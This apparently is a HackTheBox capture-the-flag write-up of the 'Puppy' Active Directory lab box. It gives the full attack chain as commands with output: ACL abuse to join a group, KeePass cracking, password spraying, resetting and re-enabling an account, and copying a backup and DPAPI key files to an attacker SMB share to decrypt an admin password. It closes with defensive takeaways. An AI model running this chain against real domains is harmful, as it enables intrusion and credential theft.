---
title: "Puppy"
slug: "puppy"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "gaining-access-to-the-dev-share"
    label: "Gaining Access to the DEV Share"
  - id: "cracking-the-keepass-vault"
    label: "Cracking the KeePass Vault"
  - id: "enabling-a-disabled-account"
    label: "Enabling a Disabled Account"
  - id: "user-flag"
    label: "User Flag"
  - id: "looting-the-site-backup"
    label: "Looting the Site Backup"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I started with an nmap service scan.

```
$ nmap 10.129.232.75 -sCV -T4 --min-rate=3000 --max-retries=3 -Pn
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-20 05:47 +0000
Nmap scan report for 10.129.232.75
Host is up (0.019s latency).
Not shown: 985 filtered tcp ports (no-response)
Bug in iscsi-info: no string output.
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-20 05:47:27Z)
111/tcp  open  rpcbind       2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
2049/tcp open  nlockmgr      1-4 (RPC #100021)
3260/tcp open  iscsi?
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-20T05:49:19
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 151.51 seconds
```

> **Note:** This is the `puppy.htb` domain controller, with NFS and iSCSI exposed alongside the usual AD services.

I added the domain and DC hostname to /etc/hosts.

```
$ echo '10.129.232.75    puppy.htb dc.puppy.htb' | sudo tee -a /etc/hosts
```

I synced my clock to the DC to avoid Kerberos time-skew errors.

```
$ sudo rdate -n 10.129.232.75
```

## Gaining Access to the DEV Share

HackTheBox provides a starting credential for this box, `levi.james:KingofAkron2025!`, so I began from an authenticated foothold rather than the exposed storage services.

I enumerated the shares and found a `DEV` share among the default ones that I had no access to.

```
$ nxc smb dc.puppy.htb -u levi.james -p KingofAkron2025! --shares
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025!
SMB         10.129.232.75   445    DC               [*] Enumerated shares
SMB         10.129.232.75   445    DC               Share           Permissions     Remark
SMB         10.129.232.75   445    DC               -----           -----------     ------
SMB         10.129.232.75   445    DC               ADMIN$                          Remote Admin
SMB         10.129.232.75   445    DC               C$                              Default share
SMB         10.129.232.75   445    DC               DEV                             DEV-SHARE for PUPPY-DEVS
SMB         10.129.232.75   445    DC               IPC$            READ            Remote IPC
SMB         10.129.232.75   445    DC               NETLOGON        READ            Logon server share
SMB         10.129.232.75   445    DC               SYSVOL          READ            Logon server share
```

I ran the BloodHound collector to map the domain.

```
$ bloodhound-ce-python -u levi.james -p 'KingofAkron2025!' -d puppy.htb -ns 10.129.232.75 --dns-tcp --zip -c all
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: puppy.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc.puppy.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.puppy.htb
INFO: Found 10 users
INFO: Found 56 groups
INFO: Found 3 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC.PUPPY.HTB
INFO: Done in 00M 07S
INFO: Compressing output into 20261120060023_bloodhound.zip
```

`levi.james` is in `HR`, which has `GenericWrite` over `Developers`. Adding `levi.james` to `Developers` should unlock the group-restricted `DEV` share.

[![BloodHound graph showing levi.james is a member of HR, which has GenericWrite over the Developers group](/images/walkthroughs/puppy/bh-levi-developers.png)](/images/walkthroughs/puppy/bh-levi-developers.png)

I used that `GenericWrite` to add `levi.james` to the `Developers` group with bloodyAD.

```
$ bloodyad -u levi.james -p KingofAkron2025! --host dc.puppy.htb add groupMember 'Developers' levi.james
[+] levi.james added to Developers
```

With the new membership, the `DEV` share is now readable.

```
$ nxc smb dc.puppy.htb -u levi.james -p KingofAkron2025! --shares
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025!
SMB         10.129.232.75   445    DC               [*] Enumerated shares
SMB         10.129.232.75   445    DC               Share           Permissions     Remark
SMB         10.129.232.75   445    DC               -----           -----------     ------
SMB         10.129.232.75   445    DC               ADMIN$                          Remote Admin
SMB         10.129.232.75   445    DC               C$                              Default share
SMB         10.129.232.75   445    DC               DEV             READ            DEV-SHARE for PUPPY-DEVS
SMB         10.129.232.75   445    DC               IPC$            READ            Remote IPC
SMB         10.129.232.75   445    DC               NETLOGON        READ            Logon server share
SMB         10.129.232.75   445    DC               SYSVOL          READ            Logon server share
```

## Cracking the KeePass Vault

Inside the `DEV` share I found and downloaded a KeePass recovery database.

```
$ smbclient -U "levi.james%KingofAkron2025!" \\\\dc.puppy.htb\\DEV
Try "help" to get a list of possible commands.
smb: \> ls
  .                                  DR        0  Sun Mar 23 07:07:57 2025
  ..                                  D        0  Sat Mar  8 16:52:57 2025
  KeePassXC-2.7.9-Win64.msi           A 34394112  Sun Mar 23 07:09:12 2025
  Projects                            D        0  Sat Mar  8 16:53:36 2025
  recovery.kdbx                       A     2677  Wed Mar 12 02:25:46 2025

		5080575 blocks of size 4096. 1644359 blocks available
smb: \> get recovery.kdbx
getting file \recovery.kdbx of size 2677 as recovery.kdbx (27.8 KiloBytes/sec) (average 27.8 KiloBytes/sec)
```

I extracted a crackable hash from the database with keepass2john.

```
$ keepass2john recovery.kdbx > keepass.hash
```

I cracked the master password with John and rockyou.

```
$ john keepass.hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 37 for all loaded hashes
Cost 2 (m) is 65536 for all loaded hashes
Cost 3 (p) is 4 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 0 for all loaded hashes
Will run 8 OpenMP threads
Note: Passwords longer than 41 [worst case UTF-8] to 124 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
Failed to use huge pages (not pre-allocated via sysctl? that's fine)
liverpool        (recovery)
1g 0:00:00:11 DONE (2026-11-21 17:15) 0.08953g/s 3.581p/s 3.581c/s 3.581C/s purple..123123
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

I used the master password to export all vault entries to a password list.

```
$ echo liverpool | keepassxc-cli export -f csv recovery.kdbx | awk -F ',' 'NR>1 {print $4}' | sed 's/"//g' > passwords.txt
Enter password to unlock recovery.kdbx:
```

I exported the list of domain users as well.

```
$ nxc smb dc.puppy.htb -u levi.james -p KingofAkron2025! --users-export users.txt
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [+] PUPPY.HTB\levi.james:KingofAkron2025!
SMB         10.129.232.75   445    DC               -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.129.232.75   445    DC               Administrator                 2025-02-19 19:33:28 0       Built-in account for administering the computer/domain
SMB         10.129.232.75   445    DC               Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.129.232.75   445    DC               krbtgt                        2025-02-19 11:46:15 0       Key Distribution Center Service Account
SMB         10.129.232.75   445    DC               levi.james                    2025-02-19 12:10:56 0
SMB         10.129.232.75   445    DC               ant.edwards                   2025-02-19 12:13:14 0
SMB         10.129.232.75   445    DC               adam.silver                   2026-11-22 01:04:29 0
SMB         10.129.232.75   445    DC               jamie.williams                2025-02-19 12:17:26 0
SMB         10.129.232.75   445    DC               steph.cooper                  2025-02-19 12:21:00 0
SMB         10.129.232.75   445    DC               steph.cooper_adm              2025-03-08 15:50:40 0
SMB         10.129.232.75   445    DC               [*] Enumerated 9 local users: PUPPY
SMB         10.129.232.75   445    DC               [*] Writing 9 local users to users.txt
```

Then I sprayed the vault passwords against the user list and hit `ant.edwards`.

```
$ nxc smb dc.puppy.htb -u users.txt -p passwords.txt --continue-on-success | grep -v [-]
SMB                      10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB                      10.129.232.75   445    DC               [+] PUPPY.HTB\ant.edwards:Antman2025!
```

## Enabling a Disabled Account

In BloodHound, `ant.edwards` is a member of the `Senior Devs` group, which has `GenericAll` over `adam.silver`.

[![BloodHound graph showing ant.edwards MemberOf Senior Devs with GenericAll over adam.silver](/images/walkthroughs/puppy/bh-ant-adam-genericall.png)](/images/walkthroughs/puppy/bh-ant-adam-genericall.png)

The account `adam.silver` is a member of `Remote Management Users`, so compromising it gives me WinRM access.

[![BloodHound graph showing adam.silver's group memberships including Remote Management Users](/images/walkthroughs/puppy/bh-adam-memberships.png)](/images/walkthroughs/puppy/bh-adam-memberships.png)

A targeted Kerberoast of `adam.silver` returned nothing.

```
$ python3 targetedKerberoast.py -u ant.edwards -p 'Antman2025!' -d puppy.htb --request adam.silver --dc-ip 10.129.232.75 -v
[*] Starting kerberoast attacks
[*] Attacking user (adam.silver)
```

I reset adam.silver's password instead.

```
$ bloodyad -u ant.edwards -p 'Antman2025!' -d puppy.htb --dc-ip 10.129.232.75 set password adam.silver 'Password123!'
[+] Password changed successfully!
```

The login attempt returned `STATUS_ACCOUNT_DISABLED`, which explained why targeted Kerberoasting failed.

```
$ nxc smb dc.puppy.htb -u adam.silver -p 'Password123!'
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\adam.silver:Password123! STATUS_ACCOUNT_DISABLED
```

> **Note:** Account state is controlled by the `userAccountControl` attribute, a bitmask where the `ACCOUNTDISABLE` bit (2) marks an account disabled. Setting the attribute to `66048` combines `NORMAL_ACCOUNT` (512) and `DONT_EXPIRE_PASSWORD` (65536) without that bit, so the account becomes active.

I cleared the disabled flag by setting `userAccountControl` to 66048.

```
$ bloodyad -u ant.edwards -p 'Antman2025!' -d puppy.htb --host dc.puppy.htb set object adam.silver userAccountControl -v 66048
[+] adam.silver's userAccountControl has been updated
```

## User Flag

With the account enabled I logged in over WinRM and read the user flag.

```
$ evil-winrm -i dc.puppy.htb -u adam.silver -p 'Password123!'

<SNIP>
*Evil-WinRM* PS C:\Users\adam.silver\Documents> cat ..\desktop\user.txt
ef36************************3209
```

## Looting the Site Backup

Enumerating the drive, I found a site backup under `C:\Backups`.

```
*Evil-WinRM* PS C:\Users\adam.silver\Documents> ls c:/


    Directory: C:\


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/9/2025  10:48 AM                Backups
d-----         5/12/2025   5:21 PM                inetpub
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         7/24/2025  12:30 PM                Program Files
d-----          5/8/2021   2:40 AM                Program Files (x86)
d-----          3/8/2025   9:00 AM                StorageReports
d-r---        11/21/2026   8:41 PM                Users
d-----         5/13/2025   4:40 PM                Windows


*Evil-WinRM* PS C:\Users\adam.silver\Documents> ls c:/backups/


    Directory: C:\backups


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          3/8/2025   8:22 AM        4639546 site-backup-2024-12-30.zip
```

I started an SMB server for the transfer.

```
$ impacket-smbserver -smb2support share ./ -username pwndalf -password 'Password123!'
```

I copied the backup to my share.

```
*Evil-WinRM* PS C:\Users\adam.silver\Documents> copy c:/backups/site-backup-2024-12-30.zip \\10.10.14.56\share
```

Then unzipped the archive.

```
$ unzip site-backup-2024-12-30.zip -d site-backup
Archive:  site-backup-2024-12-30.zip
   creating: site-backup/puppy/
<SNIP>
```

The archive was a copy of the company website, and it contained a config backup beside it.

```
$ tree site-backup/
site-backup/
└── puppy
    ├── assets
    │   ├── css
    │   │   ├── fontawesome-all.min.css
    │   │   ├── images
    │   │   │   ├── highlight.png
    │   │   │   └── overlay.png
    │   │   └── main.css
    │   ├── js
    │   │   ├── breakpoints.min.js
    │   │   ├── browser.min.js
    │   │   ├── jquery.dropotron.min.js
    │   │   ├── jquery.min.js
    │   │   ├── jquery.scrolly.min.js
    │   │   ├── main.js
    │   │   └── util.js
    │   ├── sass
    │   │   ├── libs
    │   │   │   ├── _breakpoints.scss
    │   │   │   ├── _functions.scss
    │   │   │   ├── _html-grid.scss
    │   │   │   ├── _mixins.scss
    │   │   │   ├── _vars.scss
    │   │   │   └── _vendor.scss
    │   │   └── main.scss
    │   └── webfonts
    │       ├── fa-brands-400.eot
    │       ├── fa-brands-400.svg
    │       ├── fa-brands-400.ttf
    │       ├── fa-brands-400.woff
    │       ├── fa-brands-400.woff2
    │       ├── fa-regular-400.eot
    │       ├── fa-regular-400.svg
    │       ├── fa-regular-400.ttf
    │       ├── fa-regular-400.woff
    │       ├── fa-regular-400.woff2
    │       ├── fa-solid-900.eot
    │       ├── fa-solid-900.svg
    │       ├── fa-solid-900.ttf
    │       ├── fa-solid-900.woff
    │       └── fa-solid-900.woff2
    ├── images
    │   ├── adam.jpg
    │   ├── antony.jpg
    │   ├── banner.jpg
    │   ├── jamie.jpg
    │   └── Levi.jpg
    ├── index.html
    └── nms-auth-config.xml.bak
```

The config backup held `steph.cooper`'s LDAP bind password in cleartext.

```
$ cat site-backup/puppy/nms-auth-config.xml.bak
<?xml version="1.0" encoding="UTF-8"?>
<ldap-config>
    <server>
        <host>DC.PUPPY.HTB</host>
        <port>389</port>
        <base-dn>dc=PUPPY,dc=HTB</base-dn>
        <bind-dn>cn=steph.cooper,dc=puppy,dc=htb</bind-dn>
        <bind-password>ChefSteph2025!</bind-password>
    </server>
    <user-attributes>
        <attribute name="username" ldap-attribute="uid" />
        <attribute name="firstName" ldap-attribute="givenName" />
        <attribute name="lastName" ldap-attribute="sn" />
        <attribute name="email" ldap-attribute="mail" />
    </user-attributes>
    <group-attributes>
        <attribute name="groupName" ldap-attribute="cn" />
        <attribute name="groupMember" ldap-attribute="member" />
    </group-attributes>
    <search-filter>
        <filter>(&(objectClass=person)(uid=%s))</filter>
    </search-filter>
</ldap-config>
```

## Privilege Escalation

`steph.cooper` is also a member of `Remote Management Users`.

[![BloodHound graph showing steph.cooper is a member of Remote Management Users](/images/walkthroughs/puppy/bh-steph-memberships.png)](/images/walkthroughs/puppy/bh-steph-memberships.png)

I logged in over WinRM, ran a recursive listing of the user's home directory and found DPAPI files.

```
$ evil-winrm -i dc.puppy.htb -u steph.cooper -p 'ChefSteph2025!'

<SNIP>
*Evil-WinRM* PS C:\Users\steph.cooper\Documents> gci -force -recurse ../
<SNIP>
    Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          3/8/2025   7:54 AM            414 C8D69EBE9A43E9DEBF6B5FBD48B521B9
<SNIP>
    Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          3/8/2025   7:40 AM            740 556a2412-1275-4ccf-b721-e6a0b4f90407
-a-hs-         2/23/2025   2:36 PM             24 Preferred
<SNIP>
```

I copied the DPAPI master key off to my share.

```
*Evil-WinRM* PS C:\Users\steph.cooper\Documents> copy C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407 \\10.10.14.56\share
```

I also copied the credential blob it protects.

```
*Evil-WinRM* PS C:\Users\steph.cooper\Documents> copy C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9 \\10.10.14.56\share
```

> **Note:** Saved Windows credentials are encrypted under a per-user DPAPI master key derived from the account password and SID. While I have both, I can decrypt that master key, then the credential blobs it protects.

I decrypted the master key using `steph.cooper`'s password and SID.

```
$ impacket-dpapi masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 -sid 'S-1-5-21-1487982659-1829050783-2281216199-1107' -password 'ChefSteph2025!'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : 556a2412-1275-4ccf-b721-e6a0b4f90407
Flags       :        0 (0)
Policy      : 4ccf1275 (1288639093)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
```

Using the master key I decrypted a credential blob for `steph.cooper_adm`.

```
$ impacket-dpapi credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[CREDENTIAL]
LastWritten : 2025-03-08 15:54:29+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=PUPPY.HTB
Description :
Unknown     :
Username    : steph.cooper_adm
Unknown     : FivethChipOnItsWay2025!
```

## Root Flag

BloodHound confirms `steph.cooper_adm` is a member of the `Administrators` group.

[![BloodHound graph showing steph.cooper_adm is a member of the Administrators group](/images/walkthroughs/puppy/bh-stephadm-administrators.png)](/images/walkthroughs/puppy/bh-stephadm-administrators.png)

I logged in over WinRM and read the root flag.

```
$ evil-winrm -i dc.puppy.htb -u steph.cooper_adm -p 'FivethChipOnItsWay2025!'

<SNIP>
*Evil-WinRM* PS C:\Users\steph.cooper_adm\Documents> cat ../../administrator/desktop/root.txt
a9f3************************6747
```

## Key Takeaways

**A membership-write right is a read of everything the group can reach.** `HR` held `GenericWrite` over `Developers`, so adding my account to it inherited the group's access to the `DEV` share and its KeePass database. Scope write ACLs over groups narrowly, audit them in BloodHound, and keep sensitive data off group-readable shares.

**Full control over a user includes switching a disabled account back on.** `GenericAll` over `adam.silver` let me not only reset its password but clear the `ACCOUNTDISABLE` bit in `userAccountControl`, so a disabled account became a working foothold. Control ACLs between user objects should be removed, and a dormant account that still carries rights should be deleted or de-privileged rather than only disabled.

**A shared vault's passwords become a spray list.** The `DEV` share's KeePass database cracked under rockyou, its stored entries sprayed into `ant.edwards`, and a leftover backup leaked `steph.cooper`'s LDAP bind password in cleartext. Keep vaults and backups off shares, use strong master passwords, purge stale backups, and never reuse a vault entry as a domain password.

**Admin credentials cached in a standard user's profile collapse privilege tiering.** The privileged `steph.cooper_adm` password was saved in `steph.cooper`'s profile, so compromising the standard account was enough to recover the admin with DPAPI once I had the account's password and SID. The real problem isn't DPAPI, it's an admin password sitting in a regular user's profile in the first place. Administrative accounts should be used only from dedicated admin workstations and never saved into a standard user's credential store.
